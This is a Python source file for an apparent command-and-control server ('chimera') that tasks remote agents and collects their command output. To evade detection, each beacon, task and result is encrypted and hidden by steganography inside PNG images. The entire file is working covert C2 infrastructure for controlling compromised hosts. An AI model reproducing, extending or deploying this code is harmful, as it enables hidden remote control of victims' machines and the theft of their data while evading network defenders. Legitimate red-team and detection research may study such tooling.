from __future__ import annotations

import io
import json
import logging
import time
from pathlib import Path
from typing import Any, Callable, Coroutine, Optional

from aiohttp import web
from PIL import Image

from chimera import crypto, stego
from chimera.config import ServerConfig
from chimera.database import Database
from chimera.middleware import NonceCache, RateLimiter, rate_limit_middleware, request_logging_middleware
from chimera.protocol import Envelope, MessageType, parse_legacy_or_v1, validate_timestamp

logger = logging.getLogger("chimera.http")

CARRIER_PATH = Path(__file__).resolve().parent.parent.parent / "assets" / "carrier.png"

EventCallback = Callable[[str, dict[str, Any]], Coroutine[Any, Any, None]]


class C2Server:
    def __init__(
        self,
        db: Database,
        host: str = "0.0.0.0",
        port: int = 8443,
        key: bytes = b"",
        config: ServerConfig | None = None,
        on_event: Optional[EventCallback] = None,
    ) -> None:
        if not key:
            raise ValueError("Encryption key is required — set CHIMERA_KEY environment variable")

        self.db = db
        self.host = host
        self.port = port
        self.key = key
        self._config = config
        self._on_event = on_event

        replay_window = config.replay_window_s if config else 30
        nonce_cache_size = config.nonce_cache_size if config else 10000
        rate_limit_rps = config.rate_limit_rps if config else 60.0

        self._nonce_cache = NonceCache(max_size=nonce_cache_size)
        self._replay_window_s = replay_window
        self._rate_limiter = RateLimiter(rps=rate_limit_rps)
        self._carrier: Image.Image | None = None

        middlewares = [
            request_logging_middleware(),
            rate_limit_middleware(self._rate_limiter),
        ]
        self._app = web.Application(middlewares=middlewares)
        self._runner: Optional[web.AppRunner] = None
        self._setup_routes()

    def _setup_routes(self) -> None:
        self._app.router.add_post("/beacon", self._handle_beacon)
        self._app.router.add_get("/task/{agent_id}", self._handle_task)
        self._app.router.add_post("/result/{agent_id}", self._handle_result)

    async def _emit(self, event: str, data: dict[str, Any]) -> None:
        if self._on_event:
            try:
                await self._on_event(event, data)
            except Exception:
                logger.exception("Event callback error")

    def _get_carrier(self) -> Image.Image:
        if self._carrier is None:
            self._carrier = _load_carrier()
        return self._carrier.copy()

    def _check_replay(self, nonce: str, timestamp_ms: int) -> Optional[web.Response]:
        if not nonce:
            return None

        if not validate_timestamp(timestamp_ms, self._replay_window_s):
            return web.Response(status=403, text="Request timestamp outside allowed window")

        if self._nonce_cache.seen(nonce):
            return web.Response(status=403, text="Duplicate nonce — replay rejected")

        self._nonce_cache.add(nonce)
        self._nonce_cache.evict_expired(self._replay_window_s)
        return None

    def _decrypt_and_parse(self, encrypted: bytes) -> tuple[dict[str, Any], str, int]:
        decrypted = crypto.decrypt(encrypted, self.key)
        version, payload, nonce = parse_legacy_or_v1(decrypted)
        timestamp_ms = 0
        if version >= 1:
            raw = json.loads(decrypted)
            timestamp_ms = raw.get("ts", 0)
        return payload, nonce, timestamp_ms

    async def _handle_beacon(self, request: web.Request) -> web.Response:
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)

            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)

            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err:
                return replay_err

            agent_id = payload["id"]
            hostname = payload.get("hostname", "unknown")
            ip = request.remote or "0.0.0.0"
            os_info = payload.get("os", "unknown")

            existing = await self.db.get_agent(agent_id)
            await self.db.register_agent(agent_id, hostname, ip, os_info)

            if existing is None:
                await self._emit("new_session", {
                    "id": agent_id,
                    "hostname": hostname,
                    "ip": ip,
                    "os": os_info,
                })
            else:
                await self._emit("heartbeat", {"id": agent_id})

            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Beacon error")
            return web.Response(status=400, text=str(exc))

    async def _handle_task(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        await self.db.update_heartbeat(agent_id)

        cmd = await self.db.pop_command(agent_id)
        if cmd is None:
            return web.Response(status=204)

        cmd_id, command = cmd

        envelope = Envelope.create(
            msg_type=MessageType.TASK,
            payload={"cmd_id": cmd_id, "command": command},
        )
        encrypted = crypto.encrypt(envelope.to_bytes(), self.key)

        carrier = self._get_carrier()
        stego_img = stego.embed(carrier, encrypted)

        buf = io.BytesIO()
        stego_img.save(buf, format="PNG")
        buf.seek(0)

        await self._emit("task_sent", {
            "agent_id": agent_id,
            "cmd_id": cmd_id,
            "command": command,
        })

        return web.Response(
            body=buf.read(),
            content_type="image/png",
        )

    async def _handle_result(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)

            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)

            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err:
                return replay_err

            cmd_id = payload["cmd_id"]
            output = payload.get("output", "")

            await self.db.complete_command(cmd_id, output)
            await self.db.update_heartbeat(agent_id)

            await self._emit("result_received", {
                "agent_id": agent_id,
                "cmd_id": cmd_id,
                "output": output,
            })

            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Result receive error")
            return web.Response(status=400, text=str(exc))

    async def start(self) -> None:
        self._carrier = _load_carrier()
        self._runner = web.AppRunner(self._app)
        await self._runner.setup()
        site = web.TCPSite(self._runner, self.host, self.port)
        await site.start()
        logger.info("C2 server listening on %s:%d", self.host, self.port)

    async def stop(self) -> None:
        if self._runner:
            await self._runner.cleanup()


def _load_carrier() -> Image.Image:
    if CARRIER_PATH.exists():
        return Image.open(CARRIER_PATH).convert("RGB")
    img = Image.new("RGB", (512, 512))
    pixels = []
    for y in range(512):
        for x in range(512):
            pixels.append((
                (x + y) % 256,
                (x * 2 + y) % 256,
                (y * 2 + x) % 256,
            ))
    img.putdata(pixels)
    return img


def generate_carrier_image(path: Path = CARRIER_PATH) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    img = _load_carrier()
    img.save(path, "PNG")
